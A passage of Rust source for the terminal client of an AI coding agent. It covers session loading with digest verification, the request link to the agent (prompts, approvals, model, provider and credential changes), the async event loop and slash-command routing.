///   and the second half of the answer is the sentence that says why: quietly showing an empty
///   transcript for a session that has history would misrepresent the conversation the reader is
///   in.
///
/// A live session never shows a creation time — the reader is in it — so the timestamp of an
/// empty stand-in is the epoch and the recorded path reads a real one.
fn read_through(
    loaded: Result<Session, StoreError>,
    id: &SessionId,
    frontier: &FrontierInfo,
    workspace: &str,
) -> (Session, Option<String>) {
    let wanted = frontier.event_count;
    let empty = || Session::new(id.clone(), 0, workspace);
    let session = match loaded {
        Ok(session) => session,
        Err(StoreError::NotFound { .. }) if wanted == 0 => return (empty(), None),
        Err(StoreError::NotFound { .. }) => {
            let notice = format!(
                "the agent holds {wanted} stored events of this session and the store has none; \
                 the transcript starts here"
            );
            return (empty(), Some(notice));
        }
        Err(error) => {
            tracing::warn!(%error, "the recorded history could not be read");
            let notice = format!(
                "the stored session could not be read ({error}); the transcript starts here"
            );
            return (empty(), Some(notice));
        }
    };
    let held = session.event_count();
    let Ok(prefix) = session.prefix(wanted) else {
        let notice = format!(
            "the stored session holds {held} events, fewer than the {wanted} the agent has \
             saved; it was not shown, and the transcript starts here"
        );
        return (empty(), Some(notice));
    };
    let verified = prefix
        .prefix_digest(wanted)
        .is_ok_and(|digest| digest.as_str() == frontier.prefix_blake3);
    if verified {
        (prefix, None)
    } else {
        let notice = String::from(
            "the stored session is not the one the agent is holding; it was not shown, and the \
             transcript starts here",
        );
        (empty(), Some(notice))
    }
}

impl SessionSource for Remote {
    fn session(&self) -> &Session {
        &self.session
    }

    fn workspace(&self) -> Option<&str> {
        Some(&self.workspace)
    }

    fn models(&self) -> &[String] {
        &self.models
    }

    fn allow_custom_models(&self) -> bool {
        self.allow_custom_models
    }

    fn configured_models(&self) -> Option<usize> {
        self.configured_models
    }

    fn model_efforts(&self) -> Vec<(String, Vec<String>)> {
        self.model_efforts.clone()
    }

    fn provider(&self) -> Option<&str> {
        self.provider.as_deref()
    }

    fn plan(&self) -> Option<&str> {
        self.plan.as_deref()
    }

    fn providers(&self) -> Vec<ProviderChoice> {
        self.providers.clone()
    }

    fn model(&self) -> Option<&str> {
        self.model.as_deref()
    }

    fn effort(&self) -> Option<ReasoningEffort> {
        self.effort
    }

    fn label(&self) -> Option<&str> {
        Some(&self.label)
    }

    fn name(&self) -> Option<&str> {
        self.name.as_deref()
    }

    fn accepts_prompts(&self) -> bool {
        true
    }

    fn initial_approval(&self) -> Option<ApprovalPolicy> {
        self.approval
    }

    fn initial_busy(&self) -> bool {
        self.busy
    }

    fn attach(&mut self, frames: &mpsc::Sender<Frame>) {
        let (Some(client), Some(requests)) = (self.client.take(), self.pending.take()) else {
            // Attaching twice is a caller's mistake, not a reason to take the terminal
            // down: the interface still works, it just cannot submit.
            tracing::warn!("the link was attached more than once; prompts will not be sent");
            return;
        };
        let frames = frames.clone();
        tokio::task::spawn_local(async move { pump(client, requests, frames).await });
    }

    fn submit(&mut self, prompt: String) {
        self.send(Request::Prompt { text: prompt });
    }

    fn interrupt(&mut self) {
        self.send(Request::Interrupt);
    }

    fn answer(&mut self, call_id: &str, allow: bool, always: bool) {
        // This interface offers the session's "always" and not the agent's: an approval for every
        // session is a host's to offer, beside a configuration it can record the set in.
        self.send(Request::Approve {
            call_id: call_id.to_owned(),
            allow,
            always,
            scope: ApprovalScope::Session,
        });
    }

    fn set_approval(&mut self, policy: ApprovalPolicy) {
        self.send(Request::SetApproval {
            state: wire_state(policy),
        });
    }

    fn set_model(&mut self, model: &str) {
        self.send(Request::SetModel {
            model: model.to_owned(),
        });
    }

    fn set_effort(&mut self, effort: ReasoningEffort) {
        self.send(Request::SetEffort {
            state: wire_effort(effort),
        });
    }

    fn set_provider(&mut self, provider: &str, plan: Option<&str>) {
        self.send(Request::SetProvider {
            provider: provider.to_owned(),
            plan: plan.map(str::to_owned),
        });
    }

    fn set_credential(&mut self, provider: &str, plan: Option<&str>, key: &str) {
        self.send(Request::SetCredential {
            provider: provider.to_owned(),
            plan: plan.map(str::to_owned),
            key: key.to_owned(),
        });
    }

    fn set_goal(&mut self, action: GoalAction) {
        self.send(Request::Goal { action });
    }

    fn set_context(&mut self, action: ContextAction) {
        self.send(Request::Context { action });
    }

    fn attached_to(&mut self, session: &SessionInfo) {
        // An empty session under the new id until the store is read: a conversation nobody has
        // taken a turn in has no record yet, and an empty one is the truth about it.
        self.session = Session::new(
            SessionId::new(session.session.clone()),
            0,
            self.workspace.clone(),
        );
        self.name.clone_from(&session.name);
        self.label = session
            .name
            .clone()
            .unwrap_or_else(|| short_id(&session.session));
        self.busy = session.busy;
    }

    fn new_session(&mut self) {
        self.send(Request::New { name: None });
    }

    fn handoff_draft(&mut self, name: Option<String>) {
        self.send(Request::HandoffDraft { name });
    }

    fn handoff_commit(&mut self, draft_id: &str) {
        self.send(Request::HandoffCommit {
            draft_id: draft_id.to_owned(),
        });
    }

    fn compact_draft(&mut self) {
        self.send(Request::CompactDraft);
    }

    fn compact_commit(&mut self, draft_id: &str) {
        self.send(Request::CompactCommit {
            draft_id: draft_id.to_owned(),
        });
    }

    fn stream(&self) -> Option<StreamCursor> {
        Some(StreamCursor::attached(
            self.stream.stream_epoch.clone(),
            self.stream.stream_watermark,
            self.stream.frontier.event_count,
        ))
    }

    fn opening_notice(&self) -> Option<String> {
        self.notice.clone()
    }

    fn refresh(&mut self) {
        let id = self.session.id().clone();
        if let Some(session) = reloaded(&self.store, &id) {
            self.session = session;
        }
    }
}

/// Re-reads a session from the store, or `None` when it cannot be read.
///
/// The reason this is a function rather than a method: it is the part of the interface's exit
/// that has an answer worth testing, and it takes only a store and a key. A session the store
/// has never been given — one that opened and closed without a completed turn — is not a
/// failure, so an unreadable one leaves the caller's copy in place.
fn reloaded(store: &StoreHandle, id: &SessionId) -> Option<Session> {
    let store = std::rc::Rc::clone(store);
    let id = id.clone();
    // Blocking is right here: this runs after the loop has returned and outside its task set,
    // on the way to printing a table to a terminal that is already the reader's again.
    match nanus_kernel::runtime::block_on(store.load(&id)) {
        Ok(session) => Some(session),
        Err(error) => {
            tracing::debug!(%error, "the session could not be re-read for the summary");
            None
        }
    }
}

/// Renders the interface's approval state in the link's vocabulary.
///
/// An exhaustive match, so a state the domain grows is a compile error here rather than a
/// state the interface draws wrongly.
const fn wire_state(policy: ApprovalPolicy) -> ApprovalState {
    match policy {
        ApprovalPolicy::PerCall => ApprovalState::PerCall,
        ApprovalPolicy::Permitted => ApprovalState::Permitted,
        ApprovalPolicy::AllCalls => ApprovalState::AllCalls,
    }
}

/// Renders an effort in the link's vocabulary.
///
/// An exhaustive match, so a step the ports scale grows is a compile error here rather than a
/// value the wire cannot carry.
const fn wire_effort(effort: ReasoningEffort) -> EffortState {
    match effort {
        ReasoningEffort::None => EffortState::None,
        ReasoningEffort::Minimal => EffortState::Minimal,
        ReasoningEffort::Low => EffortState::Low,
        ReasoningEffort::Medium => EffortState::Medium,
        ReasoningEffort::High => EffortState::High,
        ReasoningEffort::XHigh => EffortState::XHigh,
        ReasoningEffort::Max => EffortState::Max,
    }
}

/// Reads the link's effort into the interface's vocabulary.
const fn view_effort(state: EffortState) -> ReasoningEffort {
    match state {
        EffortState::None => ReasoningEffort::None,
        EffortState::Minimal => ReasoningEffort::Minimal,
        EffortState::Low => ReasoningEffort::Low,
        EffortState::Medium => ReasoningEffort::Medium,
        EffortState::High => ReasoningEffort::High,
        EffortState::XHigh => ReasoningEffort::XHigh,
        EffortState::Max => ReasoningEffort::Max,
    }
}

/// Flattens the agent's provider list into chooser rows.
///
/// A provider with one plan is one row named for the provider; a provider with several is one row
/// per plan, labelled `provider · plan`, because a plan is what a request actually goes to. A plan
/// this build refuses is kept as a row that carries its reason, so a reader sees it exists and why
/// it cannot be chosen rather than not seeing it at all.
fn provider_choices(providers: &[ProviderInfo]) -> Vec<ProviderChoice> {
    let mut choices = Vec::new();
    for provider in providers {
        let single = provider.plans.len() == 1;
        for plan in &provider.plans {
            choices.push(ProviderChoice {
                provider: provider.name.clone(),
                plan: plan.name.clone(),
                label: if single {
                    provider.name.clone()
                } else {
                    format!("{} · {}", provider.name, plan.name)
                },
                env: provider.credential_env.clone(),
                refused: plan.refused.clone(),
            });
        }
    }
    choices
}
const fn view_policy(state: ApprovalState) -> ApprovalPolicy {
    match state {
        ApprovalState::PerCall => ApprovalPolicy::PerCall,
        ApprovalState::Permitted => ApprovalPolicy::Permitted,
        ApprovalState::AllCalls => ApprovalPolicy::AllCalls,
    }
}

impl Remote {
    /// Hands one request to the transport task.
    fn send(&self, request: Request) {
        if self.requests.send(request).is_err() {
            // The only way this fails is that the transport task is gone, which means the
            // agent closed the link. Saying so beats a request that vanishes.
            tracing::warn!("the link is closed; the request was not sent");
        }
    }
}

/// Moves requests to the agent and frames back, for as long as the connection lasts.
///
/// One task, reading and writing at once. Reading *continuously* rather than only after a
/// prompt is the whole point: a connection is a view of a session now, so a client that
/// only listened while it had a question would miss everything the other clients did —
/// which is exactly what watching a running session means.
async fn pump(
    client: Client,
    mut requests: mpsc::UnboundedReceiver<Request>,
    frames: mpsc::Sender<Frame>,
) {
    // Split, because the two directions run at once and one borrow cannot serve both.
    let (mut reader, mut sender) = client.split();
    loop {
        tokio::select! {
            request = requests.recv() => {
                let Some(request) = request else {
                    // Every sender is gone, which means the interface is closing.
                    return;
                };
                if let Err(error) = sender.send(&request).await {
                    report(&frames, error.to_string()).await;
                    return;
                }
            }
            frame = reader.next() => {
                match frame {
                    Ok(Some(frame)) => {
                        // Every frame is forwarded: what the store already holds was never read
                        // past the frontier, so a backlog cannot repeat it, and a context frame
                        // the attachment already accounted for is dropped by the view, which
                        // holds the watermark.
                        // A receiver that has gone away means the interface is closing, so
                        // there is nobody left to tell.
                        if frames.send(frame).await.is_err() {
                            return;
                        }
                    }
                    Ok(None) => {
                        report(&frames, String::from("the agent closed the link")).await;
                        return;
                    }
                    Err(error) => {
                        report(&frames, error.to_string()).await;
                        return;
                    }
                }
            }
        }
    }
}

/// Tells the interface that the conversation ended, when it is still there to hear it.
async fn report(frames: &mpsc::Sender<Frame>, message: String) {
    let _ignored = frames.send(Frame::Failed { message }).await;
}

/// Whether there is a terminal to draw on and a keyboard to read.
///
/// Both ends are checked, because the interface needs both. `is_terminal` rather than a
/// `tty` call, which keeps the workspace's `unsafe` ban intact and avoids a
/// platform-specific branch.
///
/// This is asked *before* the terminal is taken, because taking one that is not there
/// does not fail politely: `ratatui::init` panics, so a piped invocation would abort
/// with a message about the drawing library rather than about the missing terminal.
#[must_use]
pub fn interactive() -> bool {
    io::stdout().is_terminal() && io::stdin().is_terminal()
}

/// Refuses to take a terminal that is not there.
///
/// A pure function of whether a terminal exists, so the decision can be tested without
/// one — and, more importantly, without a test that would take over the terminal when the
/// suite happens to be run from one.
///
/// # Errors
///
/// Returns the message a user sees when there is nowhere to draw.
fn require_terminal(present: bool) -> io::Result<()> {
    if present {
        return Ok(());
    }
    Err(io::Error::other(
        "the interactive interface needs a terminal on stdin and stdout",
    ))
}

/// Runs the interface for any [`SessionSource`].
///
/// # Errors
///
/// Returns an error when the terminal cannot be put into raw mode or an event cannot be
/// read. The terminal is restored either way.
pub fn run_source(source: &mut dyn SessionSource) -> io::Result<()> {
    // Checked here as well as by the caller, because this is the function that takes the
    // terminal. A guard in the caller protects the paths that exist today; this protects
    // the ones added later, and it is the last point at which the answer is still an
    // error rather than a panic.
    require_terminal(interactive())?;
    // The loop runs on the kernel runtime with a local task set, because the transport is
    // a local task: it holds an `Rc`-shared kernel and its futures are not `Send`, so
    // `tokio::spawn` cannot carry it. `spawn_local` is both legal and *driven* only inside
    // a local set, and a set that is merely entered never polls what it spawned — so the
    // set has to own the `block_on`.
    let outcome = nanus_kernel::runtime::block_on_local(async {
        let (frames, receiver) = mpsc::channel::<Frame>(FRAME_BUFFER);
        // Attached inside the task set, so the transport it starts is polled by the same
        // set that runs the loop.
        source.attach(&frames);
        event_loop(source, receiver).await
    });
    // Torn down outside the runtime: shutting a composition down drives its own
    // `block_on`, which cannot be nested inside a running one. A shutdown that fails still
    // exits — the terminal has already been restored by the guard, and the run is over.
    if let Err(error) = source.shutdown() {
        tracing::warn!(%error, "the source did not shut down cleanly");
    }
    // The summary, printed here rather than in the loop because this is where the terminal is
    // known to be the reader's again: the guard that put it into raw mode and the alternate
    // screen was dropped when the loop returned, so these lines land on the screen the shell
    // will carry on from rather than on a screen about to be erased.
    //
    // Only on a clean exit. A loop that failed is reported as the failure it is, and a table
    // of figures in front of that error would bury the one line that says what went wrong.
    if let Ok(stats) = &outcome {
        // Re-read before the table is built, so the session's own rows describe what happened
        // rather than the snapshot this client attached with. A live agent writes turns to the
        // store as they end, and that store, not the copy held here, is what the summary is a
        // claim about — the copy predates every turn this interface watched.
        source.refresh();
        let summary = crate::summary::session_summary(source.session(), source.label(), stats);
        // Written rather than printed: a library does not own the process's stdout — the
        // workspace forbids the `print!` that would assume it does — and a write that fails
        // is not worth failing the run for. The interface has already done its work; the
        // summary is what it leaves behind, and a reader whose stdout has gone away has
        // bigger things to be told about than this.
        let mut out = io::stdout();
        let _ = out.write_all(summary.as_bytes());
        let _ = out.flush();
    }
    outcome.map(|_stats| ())
}

/// Builds the view the interface opens with, from the source and the configuration.
///
/// Separate from the event loop so the loop is about waiting on two sources rather than
/// about assembling a view, and so the terminal is taken only once a view exists: a
/// configuration that cannot be read is then a sentence on stderr rather than an abort with
/// a screen already in raw mode.
///
/// # Errors
///
/// Returns the error from reading the configuration.
fn opening_view(source: &dyn SessionSource) -> io::Result<ViewState> {
    let preferences = configured_preferences()?;
    // Read here, at the boundary with the terminal, rather than inside the view: the
    // environment is a property of this run, and a view built with one would render
    // differently in a test that happened to inherit `NO_COLOR` from whatever ran it.
    let no_color = no_color_requested(std::env::var_os("NO_COLOR").as_deref());
    Ok(view_of(source, &preferences, no_color))
}

/// Builds the opening view from what was read: the source, the preferences, and `NO_COLOR`.
///
/// The half of [`opening_view`] that touches neither a file nor the environment, so that what a
/// preference does to the view is a thing a test can state. `NO_COLOR` is applied on top of
/// whichever palette was configured, never instead of it: it takes the colours out and leaves the
/// emphasis and the focus the palette chose.
fn view_of(source: &dyn SessionSource, preferences: &Preferences, no_color: bool) -> ViewState {
    let mut view = ViewState::new();
    view.detail = preferences.detail;
    view.markdown = preferences.markdown;
    view.mermaid = preferences.mermaid;
    view.theme = if no_color {
        preferences.theme.without_color()
    } else {
        preferences.theme
    };
    view.mouse_enabled = preferences.mouse;
    // The transcript comes from the session itself, so a recorded one looks exactly like
    // the live conversation it was: same event log, same rendering. The one difference is
    // the header, which belongs to a recording and to nothing else.
    let viewing_only = !source.accepts_prompts();
    view.transcript = if viewing_only {
        crate::replay::recording_of(source.session())
    } else {
        crate::replay::transcript_of(source.session())
    };
    // Mode is taken from the recorded policy even in a recording; a live status is authoritative
    // if another viewer changed it after the attachment snapshot.
    view.context_mode = source
        .session()
        .log()
        .events()
        .iter()
        .rev()
        .find_map(|event| {
            if let nanus_domain::SessionEvent::ContextMode { payload } = event {
                Some(payload.policy.mode)
            } else {
                None
            }
        })
        .unwrap_or_default();
    view.tokens_used = u64::from(source.session().usage_totals().total_tokens());
    // The goal the replay ended on, so the frame an attachment sends about the same goal is not
    // drawn a second time.
    view.goal_shown = source
        .session()
        .goal()
        .map(|goal| crate::replay::goal_line(Some(&goal)));
    // The decisions the replay drew, so the frame a backlog carries for the same decision is
    // not drawn a second time.
    view.decisions_shown = replayed_decisions(source.session());
    if let Some(stream) = source.stream() {
        view.stream = stream;
    }
    view.attached_id = Some(source.session().id().as_str().to_owned());
    // Said where the reader will see it first: the stored session could not be read through the
    // frontier the agent named, and an empty transcript is not to be taken for an empty session.
    if let Some(notice) = source.opening_notice() {
        view.transcript.push(Entry::notice(notice));
    }
    // Opening at the end, or part way back from it: the offset is applied on the first
    // render, when the viewport it is measured against is known.
    view.pending_scroll_back = Some(source.initial_scroll());
    view.label = source.label().map(str::to_owned);
    view.model = source.model().map(str::to_owned);
    view.models = source.models().to_vec();
    view.allow_custom_models = source.allow_custom_models();
    view.configured_models = source.configured_models().unwrap_or_else(|| {
        if view.allow_custom_models {
            view.models
                .len()
                .min(nanus_link::MAX_OFFERED_MODELS.saturating_sub(1))
        } else {
            view.models.len()
        }
    });
    view.model_efforts = source.model_efforts().into_iter().collect();
    view.refresh_effort_levels();
    view.provider = source.provider().map(str::to_owned);
    view.plan = source.plan().map(str::to_owned);
    view.providers = source.providers();
    view.effort = source.effort().map(|effort| effort.as_str().to_owned());
    // Only when one was asked for: the default is already the fail-closed state, and a live
    // conversation overwrites this with the agent's own answer as soon as it is attached.
    if let Some(policy) = source.initial_approval() {
        view.approval = policy;
    }
    // A session attached to mid-turn is already busy, and nothing else in the frames tells
    // the interface so: the prompt that started the turn is behind it. Drawing it as ready
    // would send the reader's next prompt to an agent that cannot take it, so the state is
    // taken from the attachment and the first prompt is queued like any other.
    if source.initial_busy() {
        view.busy = true;
        view.status = String::from("a turn is already running");
    }
    if viewing_only {
        view.status = String::from(recording_status());
    }
    view
}

/// The recording's startup hint matches the global key behavior, not the old Ctrl+C exit.
const fn recording_status() -> &'static str {
    "viewing a recorded session · Ctrl+Q quits · Ctrl+C copies"
}

/// The context decisions a replay of `session` draws, keyed as [`decision_key`] keys them.
fn replayed_decisions(session: &Session) -> std::collections::BTreeSet<String> {
    session
        .log()
        .events()
        .iter()
        .filter_map(|event| match event {
            nanus_domain::SessionEvent::ContextDecision { payload } => Some(decision_key(
                &payload.decision_id,
                wire_outcome(payload.outcome),
            )),
            _ => None,
        })
        .collect()
}

/// What identifies one decision line: the decision and what became of it.
fn decision_key(decision_id: &str, outcome: DecisionState) -> String {
    format!("{decision_id}:{outcome:?}")
}

/// Renders a recorded outcome in the link's vocabulary, so the two keys compare.
///
/// An exhaustive match, so an outcome the domain grows is a compile error here.
const fn wire_outcome(outcome: nanus_domain::context::managed::DecisionOutcome) -> DecisionState {
    use nanus_domain::context::managed::DecisionOutcome;
    match outcome {
        DecisionOutcome::Staged => DecisionState::Staged,
        DecisionOutcome::Accepted => DecisionState::Accepted,
        DecisionOutcome::Rejected => DecisionState::Rejected,
        DecisionOutcome::Cancelled => DecisionState::Cancelled,
    }
}

/// Reads a wire outcome back into the domain's, for the replay's wording.
const fn domain_outcome(outcome: DecisionState) -> nanus_domain::context::managed::DecisionOutcome {
    use nanus_domain::context::managed::DecisionOutcome;
    match outcome {
        DecisionState::Staged => DecisionOutcome::Staged,
        DecisionState::Accepted => DecisionOutcome::Accepted,
        DecisionState::Rejected => DecisionOutcome::Rejected,
        DecisionState::Cancelled => DecisionOutcome::Cancelled,
    }
}

/// The event loop: draw, then wait for a keystroke or for the agent to say something.
///
/// Asynchronous rather than a blocking poll for input, and that is the whole point. The
/// link is a local task on this same thread, so waiting synchronously for a key — or
/// sleeping for a redraw tick — would stop the agent's frames from being read at all. The
/// interface would show a frozen turn and then deliver the entire answer at once, which
/// is exactly the freeze the local task exists to prevent.
/// Runs the interface until the reader leaves it.
///
/// Returns what the interface measured while it was open, which is what the summary printed
/// on the way out reports alongside the session's own totals. It cannot be read off the
/// session afterwards: only the process that watched the responses arrive knows how fast they
/// arrived, and that process is this one.
async fn event_loop(
    source: &mut dyn SessionSource,
    mut frames: mpsc::Receiver<Frame>,
) -> io::Result<Throughput> {
    // What `!` commands report, on a channel of its own: a command is a task, and its answer arrives
    // whenever it finishes rather than in step with anything else happening here.
    let (shells, mut ran) = mpsc::unbounded_channel::<crate::shell::Outcome>();
    // Built before the terminal is taken, so a configuration that cannot be read is a
    // sentence on stderr rather than an abort with a screen already in raw mode.
    let mut view = opening_view(source)?;
    // The workspace's files, walked on demand rather than at startup: most sessions never type an
    // `@`, and a walk of a large tree is work nobody asked for until then.
    let mut files: Option<Vec<String>> = None;
    let mut guard = TerminalGuard::enter(view.mouse_enabled);

    let mut events = EventStream::new();
    // The one clock the view is told about. It is read here, on a wake-up, and never by the view:
    // the only thing that needs it is how long a question has been in front of a quiet keyboard.
    let clock = Instant::now();

    loop {
        guard.terminal().draw(|frame| view.render(frame))?;
        // The clock is read again now that the frame is on screen, and a question the frame
        // showed for the first time is quiet from here rather than from when it arrived.
        view.now = clock.elapsed();
        view.questions_drawn();
        // Redrawn after every wake-up rather than on a timer: every reason to redraw is either a
        // keystroke or a frame from the agent, and both arrive here. A wake-up takes everything
        // that is waiting — every queued frame, every queued key — so a burst is one frame.
        tokio::select! {
            event = events.next() => {
                let Some(event) = event else {
                    // The event stream ended, which means there is no keyboard left to
                    // read. Leaving is the only sensible answer.
                    break;
                };
                let now = || clock.elapsed();
                let mut wake = Wake {
                    view: &mut view,
                    files: &mut files,
                    source: &mut *source,
                    shells: &shells,
                };
                if take_events(event, &mut events, &now, &mut wake).await? {
                    break;
                }
            }
            outcome = ran.recv() => {
                if let Some(outcome) = outcome {
                    shell_finished(&outcome, &mut view);
                }
            }
            frame = frames.recv() => {
                // The sender is cloned into the transport task and lives as long as it
                // does, so a closed channel means the transport ended; the loop keeps
                // drawing, because a reader may still be scrolling.
                let Some(frame) = frame else {
                    continue;
                };
                view.now = clock.elapsed();
                // Frames arrive in bursts — one per streamed fragment — and each redraw
                // costs a full frame, so the queue is emptied before the next one.
                receive_burst(frame, &mut frames, source, &mut view);
                // Applying a burst takes time, and the view is told how late it now is.
                view.now = clock.elapsed();
            }
        }
        // A switch that failed left the connection following nothing, so the interface leaves
        // with the reason as its error: the terminal is restored by the guard, no summary is
        // printed for a conversation the reader is no longer in, and the process exits non-zero.
        if let Some(reason) = view.ended.take() {
            return Err(io::Error::other(reason));
        }
        // A turn ends with a frame and never with a keystroke, so this is the only place
        // the agent can become ready for the next prompt. Checked after every wake-up
        // rather than only after an ending, because it is a no-op unless a turn just
        // closed with something waiting.
        flush_queue(source, &mut view);
    }
    Ok(view.stats)
}

/// What a terminal event acts on: the view, and the things a keystroke can reach through it.
struct Wake<'a> {
    view: &'a mut ViewState,
    /// The workspace's files, listed when a mention first needs them.
    files: &'a mut Option<Vec<String>>,
    source: &'a mut dyn SessionSource,
    /// Where a `!` command reports when it finishes.
    shells: &'a mpsc::UnboundedSender<crate::shell::Outcome>,
}

/// The most terminal events taken between two frames.
///
/// A burst is drawn once, but a keyboard held down or a terminal typing a long paste never
/// runs out of events, and a screen that is not drawn until it does is a frozen one.
const EVENT_BURST: usize = 256;

/// Takes a terminal event and every event already waiting behind it, returning whether one of
/// them asked to leave.
///
/// A frame is drawn once for the lot. It used to be drawn after each event, which is what a
/// reader pressing a key wants and not what a burst needs: a held key, a drag of the mouse, or
/// text a terminal types rather than pastes arrives as hundreds of events at once, and every
/// one of them paid for a frame — and for the whole draft to be wrapped again — that was
/// replaced before anyone could have seen it. Thirty-two thousand typed characters took
/// thirteen seconds to arrive.
///
/// Two things end a burst early. [`EVENT_BURST`] events, so a flood still draws. And an event
/// that opens or closes a dialog: what the keys after it mean depends on a dialog the reader
/// has not been shown yet, so it is drawn before they are read.
///
/// `now` is the clock, read once per event, which is how time reaches the view.
async fn take_events<S>(
    first: io::Result<TerminalEvent>,
    events: &mut S,
    now: &dyn Fn() -> core::time::Duration,
    wake: &mut Wake<'_>,
) -> io::Result<bool>
where
    S: futures::Stream<Item = io::Result<TerminalEvent>> + Unpin,
{
    let mut next = Some(first);
    let mut taken = 0_usize;
    while let Some(event) = next.take() {
        let event = event?;
        let shown = wake.view.active_modal();
        wake.view.now = now();
        if on_terminal_event(event, wake).await {
            return Ok(true);
        }
        taken = taken.saturating_add(1);
        if taken >= EVENT_BURST || wake.view.active_modal() != shown {
            break;
        }
        // Only what is already waiting: the stream is asked first, and when it has nothing
        // the second arm is ready at once. The stream is polled with this task's own waker
        // either way, so an event that arrives later still wakes the loop.
        next = tokio::select! {
            biased;
            event = events.next() => event,
            () = core::future::ready(()) => None,
        };
    }
    Ok(false)
}

/// Routes one terminal event, returning whether it asked to leave.
async fn on_terminal_event(event: TerminalEvent, wake: &mut Wake<'_>) -> bool {
    let Wake {
        view,
        files,
        source,
        shells,
    } = wake;
    match event {
        // Mouse events are routed apart from the keyboard, so the key handling stays the one
        // flat match it always was.
        TerminalEvent::Mouse(mouse) => {
            handle_pointer(mouse, view, files, source.workspace());
            false
        }
        // A paste is text, and is routed as text: it never passes through the key handling,
        // so nothing in it can submit a prompt or answer a question.
        TerminalEvent::Paste(text) => {
            handle_paste(&text, view);
            refresh_mentions(view, files, source.workspace());
            false
        }
        // Windows reports both press and release; only a press is a keystroke.
        TerminalEvent::Key(key) if key.kind == KeyEventKind::Press => {
            let outcome = handle_key(key, view);
            // After every keystroke, because a mention is a property of the text.
            refresh_mentions(view, files, source.workspace());
            act_on(outcome, view, &mut **source, shells).await
        }
        _ => false,
    }
}

/// Does what a keystroke asked for, returning whether it asked to leave.
async fn act_on(
    outcome: Outcome,
    view: &mut ViewState,
    source: &mut dyn SessionSource,
    shells: &mpsc::UnboundedSender<crate::shell::Outcome>,
) -> bool {
    match outcome {
        Outcome::Quit => return true,
        Outcome::Interrupt => {
            // The turn ends when the agent says it did, with a frame carrying
            // the reason — so this only says what has been asked for, and the
            // transcript gets the ending it would have got anyway.
            view.status = String::from("stopping");
            source.interrupt();
        }
        Outcome::Answer {
            call_id,
            allow,
            always,
        } => {
            answer_and_report(&call_id, allow, always, source, view);
        }
        Outcome::Copy => copy_selection(&system_clipboard, view).await,
        Outcome::CopyText(text) => copy_ui_text(&text, &system_clipboard, view).await,
        Outcome::PasteImage => {
            paste_image(&crate::paste::from_clipboard, source.workspace(), view);
        }
        Outcome::OpenPermissions => {
            view.open_permissions();
            view.status = String::from("permission: Enter applies, Esc cancels");
        }
        Outcome::SetContext(action) => request_context(action, source, view),
        Outcome::ClearSession { .. }
        | Outcome::CommitHandoff { .. }
        | Outcome::CommitCompact(_) => session_outcome(outcome, source, view),
        Outcome::SetModel(requested) => switch_model(requested, source, view),
        Outcome::SetEffort(step) => set_effort_word(&step, source, view),
        Outcome::SetProvider { provider, plan } => {
            request_switch(&provider, &plan, source, view);
        }
        Outcome::SetCredential {
            provider,
            plan,
            key,
        } => {
            store_credential(&provider, plan.as_deref(), &key, source, view);
        }
        Outcome::CycleEffort => cycle_effort(source, view),
        Outcome::SetApproval(policy) => set_approval(policy, source, view),
        Outcome::Submit(prompt) => {
            if submitted(prompt, source, view, shells, &system_clipboard).await {
                return true;
            }
        }
        Outcome::Continue => {}
    }
    false
}

/// What the event loop should do with a submitted line.
#[derive(Clone, PartialEq, Eq, Debug)]
enum Routed {
    /// Send it to the model.
    Send(String),
    /// Leave the interface.
    Leave,
    /// Write the session's figures into the transcript.
    ///
    /// Routed rather than said, because the text is not known until the view is: the router is a
    /// pure function of the line and what the source accepts, and the figures are state.
    Stats,
    /// Draw the key list.
    ///
    /// Routed for the same reason as [`Routed::Stats`]: the list is an overlay the view owns,
    /// and the router is a pure function of the line.
    Help,
    /// Empty the transcript.
    ///
    /// Routed for the same reason as [`Routed::Stats`]: the draft and the toggles are the
    /// view's state, and clearing one of them is not something a router can do.
    Clear,
    /// Put the newest answer on the clipboard.
    ///
    /// Routed for the same reason as [`Routed::Stats`]: the range is a fact about the rendered
    /// transcript, which the view holds and the router does not.
    Copy,
    /// Run this shell command, in the interface's own shell rather than the agent's.
    ///
    /// Routed for the same reason as [`Routed::Stats`]: the transcript entry and the status line are
    /// the view's, and the router is a pure function of the line.
    Shell(String),
    /// Switch to this model, or cycle when nothing is named.
    ///
    /// Routed for the same reason as [`Routed::Stats`]: which models exist is the agent's
    /// answer, carried in the handshake and held by the view, and a router that decided a
    /// switch was valid would be a second list of model ids to keep true.
    SetModel(Option<String>),
    /// Open the model selector, where a model is chosen from the list the agent offered.
    ///
    /// Routed for the same reason as [`Routed::SetModel`]: the list and the selection are the
    /// view's, and the router is a pure function of the line. A bare `/model` asks for this
    /// rather than a blind cycle, so a reader reads the ids before choosing one.
    Models,
    /// Choose an effort: open the chooser when nothing is named, and set the named step when it is.
    ///
    /// Routed for the same reason as [`Routed::Models`]: the steps the current model takes are the
    /// view's state, carried in the handshake, and the router cannot know them.
    Efforts(Option<String>),
    /// Choose a provider: open the chooser when nothing is named, and switch to the named one when
    /// it is.
    ///
    /// Routed for the same reason as [`Routed::Models`]: the providers and plans exist are the
    /// agent's answer, held by the view, and a router that decided a name was valid would be a
    /// second provider table to keep true.
    Provider(Option<String>),
    /// Change or read the session's goal, as `/goal` asked.
    ///
    /// Routed for the same reason as [`Routed::SetModel`]: the goal is the agent's session state,
    /// the interface is only a view of it, and the router is a pure function of the line.
    Goal(GoalAction),
    /// Read or reset the session's managed context, as `/context` asked.
    ///
    /// Routed for the same reason as [`Routed::Goal`]: the context is the agent's session state.
    Context(ContextAction),
    /// Open the context chooser, or review the impact of a named change.
    ContextChooser(Option<crate::context::ContextChoice>),
    /// Confirm a clear of the attached conversation, after its warning.
    ClearSession,
    /// Draft a handoff into a new session, named if the word after the command names it.
    Handoff(Option<String>),
    /// Draft a compaction of the attached legacy session.
    Compact,
    /// Say this in the transcript instead.
    Say(String),
}

/// Routes a submitted line: the interface's own commands first, then whether the source can
/// take a prompt at all.
///
/// Commands are answered before the source is consulted, which is what makes them work in
/// every mode: a recorded session cannot be talked to, and `/exit` still has to leave it.
fn route_submission(prompt: String, accepts_prompts: bool) -> Routed {
    match submission_of(&prompt) {
        Submission::Run(Command::Exit) => Routed::Leave,
        Submission::Run(Command::Stats) => Routed::Stats,
        Submission::Run(Command::Help) => Routed::Help,
        // `/clear` is the session-level control on a live session, and the screen-only erasure it
        // always was on a recording, where there is no session to stop.
        Submission::Run(Command::Clear) => {
            if accepts_prompts {
                Routed::ClearSession
            } else {
                Routed::Clear
            }
        }
        Submission::Run(Command::Handoff) => {
            if accepts_prompts {
                handoff_route(&prompt)
